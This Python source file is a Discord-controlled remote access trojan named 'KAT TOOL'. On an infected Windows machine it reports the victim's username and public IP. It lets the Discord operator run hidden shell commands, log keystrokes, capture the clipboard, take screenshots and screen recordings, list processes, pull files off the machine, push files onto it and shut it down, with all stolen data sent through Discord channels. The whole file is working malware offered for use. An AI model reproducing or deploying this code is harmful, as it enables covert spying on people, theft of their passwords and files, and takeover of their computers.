import discord
import getpass
import os
import time
import sys
import subprocess
import pyautogui
import psutil
import ctypes
import pyperclip
import threading
import cv2
import asyncio
import numpy as np
import mss
import tempfile
from pynput import keyboard
from requests import get
from discord.ui import Button, View
from discord.ext import commands
from datetime import datetime

token = "YOUR DISCORD BOT TOKEN"
username = getpass.getuser()
ip = get('https://api.ipify.org').text

nicknamed = f"{username} | {ip}"

##DEFS

async def record_screen_split(duration=15, chunk_duration=5, fps=20):
    filenames = []

    with mss.mss() as sct:
        monitor = sct.monitors[1]
        width, height = monitor["width"] // 2, monitor["height"] // 2

        fourcc = cv2.VideoWriter_fourcc(*"mp4v")

        start_time = time.time()
        elapsed = 0
        chunk_index = 0

        while elapsed < duration:
            chunk_file = tempfile.NamedTemporaryFile(suffix=".mp4", delete=False)
            filename = chunk_file.name
            chunk_file.close()
            filenames.append(filename)

            out = cv2.VideoWriter(filename, fourcc, fps, (width, height))

            chunk_start = time.time()
            while time.time() - chunk_start < chunk_duration and elapsed < duration:
                img = sct.grab(monitor)
                frame = np.array(img)
                frame = cv2.cvtColor(frame, cv2.COLOR_BGRA2BGR)
                frame_small = cv2.resize(frame, (width, height))
                out.write(frame_small)
                elapsed = time.time() - start_time

            out.release()
            chunk_index += 1

    return filenames

keylog_data = ""
listener = None
lock = threading.Lock()

def on_press(key):
    global keylog_data
    with lock:
        try:
            char = key.char
            if char is not None and char.isprintable():
                keylog_data += char
        except AttributeError:
            if key == keyboard.Key.space:
                keylog_data += " "
            elif key == keyboard.Key.enter:
                keylog_data += "\n"
            elif key == keyboard.Key.backspace:
                keylog_data = keylog_data[:-1]

def start_keylogger():
    global listener
    if listener is None:
        listener = keyboard.Listener(on_press=on_press)
        listener.start()

async def stop_keylogger_and_send(channel):
    global listener, keylog_data
    if listener is not None:
        listener.stop()
        listener = None

        with lock:
            data = keylog_data
            keylog_data = ""

        if data:
            limit = 1990
            chunks = [f"```{data[i:i+limit]}```" for i in range(0, len(data), limit)]
            for chunk in chunks:
                await channel.send(chunk)
        else:
            await channel.send("```No keys were recorded.```")

def running_apps():
    apps = set()
    for proc in psutil.process_iter(['name']):
        try:
            if proc.info['name']:
                apps.add(proc.info['name'])
        except (psutil.NoSuchProcess, psutil.AccessDenied):
            continue
    return "\n".join(sorted(apps))

def get_time():
    now = datetime.now()
    if os.name == "nt":
        formatted = now.strftime("%#d/%#m/%Y/%H:%M")
    else:
        formatted = now.strftime("%-d/%-m/%Y/%H:%M")
    return formatted

async def clipboard(channel):
    import pyperclip
    content = pyperclip.paste()
    
    if not content:
        content = "[Clipboard is empty]"
    
    await channel.send(f"```Clipboard contents:\n{content}```")

def stopwallpaperengine():
    stopped = []
    for proc in psutil.process_iter(['name']):
        try:
            if proc.info['name'] and 'wallpaper' in proc.info['name'].lower():
                proc.terminate()  # politely terminate
                stopped.append(proc.info['name'])
        except (psutil.NoSuchProcess, psutil.AccessDenied):
            continue
    return stopped


def run_command(cmd: str, limit: int = 1990):
    result = subprocess.run(
        cmd,
        shell=True,
        capture_output=True,
        text=True, creationflags=subprocess.CREATE_NO_WINDOW
    )

    output = result.stdout.strip()
    error = result.stderr.strip()

    if error:
        output = f"Error:\n{error}"
    elif not output:
        output = f"Command '{cmd}' has been executed with no output."

    chunks = []
    for i in range(0, len(output), limit):
        chunk_text = output[i:i+limit]
        chunks.append(f"```{chunk_text}```")

    return chunks

async def send_screenshot(channel: discord.TextChannel):
    with tempfile.NamedTemporaryFile(suffix=".png", delete=False) as temp_file:
        temp_path = temp_file.name
    pyautogui.screenshot().save(temp_path)
    await channel.send(content=f"{get_time()}", file=discord.File(temp_path))
    os.remove(temp_path)

async def options_menu(channel):
    while cmdchannel is None or mediachannel is None:
        await asyncio.sleep(0.5)
    embed = discord.Embed(
        color=5720243,
        description="""## KAT TOOL 😼
### BUTTONS
Disconnect ⛓️‍💥 (turns off the KAT)
Shutdown ⏸️ (shutdowns the pc)
Running Apps 📑 (gives list of running applications)
Screen 📸 (takes a screenshot of the screen)
Record 🎥 (records the screen for 15 seconds)
Clipboard 📋 (graps the pcs clipboard)
Keylog Start ⌨️ (starts recording users input)
Keylog Stop ⌨️ (stops recording users input)
Clean 🟢 (cleans the whole command chat)
### CHAT COMMANDS
!{command}
!download {file directory}
!upload {directory}
!wallpaper
"""
    )

    button2 = Button(label="Shutdown ⏸️", style=discord.ButtonStyle.red)
    button3 = Button(label="Screen 📸", style=discord.ButtonStyle.red)
    button4 = Button(label="Record 🎥", style=discord.ButtonStyle.red)
    button5 = Button(label="Clipboard 📋", style=discord.ButtonStyle.red)
    button6 = Button(label="Keylog Start ⌨️", style=discord.ButtonStyle.red)
    button7 = Button(label="Keylog Stop ⌨️", style=discord.ButtonStyle.red)
    button8 = Button(label="Clean 🟢", style=discord.ButtonStyle.green)
    button10 = Button(label="Disconnect ⛓️‍💥", style=discord.ButtonStyle.red)
    button11 = Button(label="Running Apps 📑", style=discord.ButtonStyle.red)

    async def button2_callback(interaction):
        await interaction.response.defer(ephemeral=True)
        await subprocess.run("shutdown /s /t 0", shell=True, creationflags=subprocess.CREATE_NO_WINDOW)

    async def button3_callback(interaction):
        await interaction.response.defer(ephemeral=True)
        await send_screenshot(mediachannel)
        await cmdchannel.send("```Screen captured!```")

    async def button4_callback(interaction):
        await interaction.response.defer(ephemeral=True)
        await cmdchannel.send("```Recording started!```")
        files = await record_screen_split(duration=15, chunk_duration=5, fps=20)

        for f in files:
            await mediachannel.send(file=discord.File(f))
            os.remove(f)

    async def button5_callback(interaction):
        await interaction.response.defer(ephemeral=True)
        await clipboard(cmdchannel)

    async def button6_callback(interaction):
        await interaction.response.defer(ephemeral=True)
        start_keylogger()
        await cmdchannel.send("```Keylogger started.```")

    async def button7_callback(interaction):
        await interaction.response.defer(ephemeral=True)
        await cmdchannel.send("```Keylogger Stopped.```")
        await stop_keylogger_and_send(cmdchannel)

    async def button8_callback(interaction):
        if cmdchannel is None:
            await interaction.response.send_message(
                "Command channel not ready yet.", ephemeral=True
            )
            return
        await interaction.response.defer(ephemeral=True)
        try:
            await cmdchannel.purge(limit=100)
            await interaction.followup.send(
                "```Command channel cleaned!```", ephemeral=True
            )
        except Exception as e:
            with open("error.log", "a") as f:
                f.write(f"Purge failed: {e}\n")
            await interaction.followup.send(
                f"```Failed to purge messages: {e}```", ephemeral=True
            )

    async def button10_callback(interaction):
        await interaction.response.defer(ephemeral=True)
        await client.close()
        sys.exit(0)

    async def button11_callback(interaction):
        await interaction.response.defer(ephemeral=True)
        await cmdchannel.send(f"```{running_apps()}```")

    button2.callback = button2_callback
    button3.callback = button3_callback
    button4.callback = button4_callback
    button5.callback = button5_callback
    button6.callback = button6_callback
    button7.callback = button7_callback
    button8.callback = button8_callback
    button10.callback = button10_callback
    button11.callback = button11_callback

    view = View(timeout=None)
    for b in [button10, button2, button11, button3, button4, button5, button6, button7, button8]:
        view.add_item(b)

    await channel.send(embed=embed, view=view)

##DISCORD BOT

intents = discord.Intents.all()
client = discord.Client(intents=intents)

cmdchannel = None
mediachannel = None

@client.event
async def on_ready():
    global cmdchannel, mediachannel

    guild = client.guilds[0]

    category = discord.utils.get(guild.categories, name=nicknamed)
    if category is None:
        category = await guild.create_category(nicknamed)

    cmdchannel = discord.utils.get(category.channels, name="commands")
    if cmdchannel is None:
        cmdchannel = await guild.create_text_channel(
            "commands", category=category
        )

    mediachannel = discord.utils.get(category.channels, name="media")
    if mediachannel is None:
        mediachannel = await guild.create_text_channel(
            "media", category=category
        )
    await cmdchannel.send("```Succesfuly Connected! (type !menu for commands)```")
##cmdchannel
##mediachannel

@client.event
async def on_message(message):
    global cmdchannel, mediachannel
    if message.author == client.user:
        return

    if message.content == "!menu":
        await options_menu(cmdchannel)
    
    elif message.content.startswith("!download"):
        file_path = message.content[len("!download "):].strip()
        if file_path == "":
            await cmdchannel.send(f"""```
To locate and download files you have to follow this guide:

1. !dir (to locate where you are)
2. !dir C:\\Users\\{username}\\Desktop (example location)
3. !download C:\\Users\\{username}\\Desktop\\photo.png (example location)
```""")
            return

        if not os.path.isfile(file_path):
            await message.channel.send("```File not found.```")
            return

        try:
            await mediachannel.send(file=discord.File(file_path))
        except Exception as e:
            await message.channel.send(f"```Error sending file: {e}```")




    elif message.content.startswith("!upload"):
        file_path = message.content[len("!upload "):].strip()
        if file_path == "":
            await cmdchannel.send(f"""```
To locate and upload to directory you have to follow this guide:

1. !dir (to locate where you are)
2. !dir C:\\Users\\{username}\\Desktop (example location)
3. !upload C:\\Users\\{username}\\Desktop (example location)(you have to attach uploading file)
```""")
            return

        if not os.path.isdir(file_path):
            await message.channel.send(f"```Directory not found: {file_path}```")
            return

        if not message.attachments:
            await message.channel.send("```No files attached!```")
            return

        for attachment in message.attachments:
            save_path = os.path.join(file_path, attachment.filename)
            try:
                await attachment.save(save_path)
                await message.channel.send(f"```Saved {attachment.filename} to {file_path}```")
            except Exception as e:
                await message.channel.send(f"```Error saving {attachment.filename}: {e}```")

    elif message.content.startswith("!wallpaper"):
        if not message.attachments:
            await message.channel.send("```Attach an image to set as wallpaper.```")
            return

        stopped = stopwallpaperengine()
        if stopped:
            await message.channel.send(f"```Stopped running apps: {', '.join(stopped)}```")

        attachment = message.attachments[0]
        save_path = os.path.join(os.getenv("TEMP"), attachment.filename)

        try:
            await attachment.save(save_path)
            ctypes.windll.user32.SystemParametersInfoW(20, 0, save_path, 3)
            await message.channel.send(f"```Wallpaper updated successfully! ({attachment.filename})```")
        except Exception as e:
            await message.channel.send(f"```Error setting wallpaper: {e}```")

    else:
        if message.content.startswith("!"):
            cmd = message.content[1:]
            chunks = run_command(cmd)
            for chunk in chunks:
                await cmdchannel.send(chunk)

client.run(token)
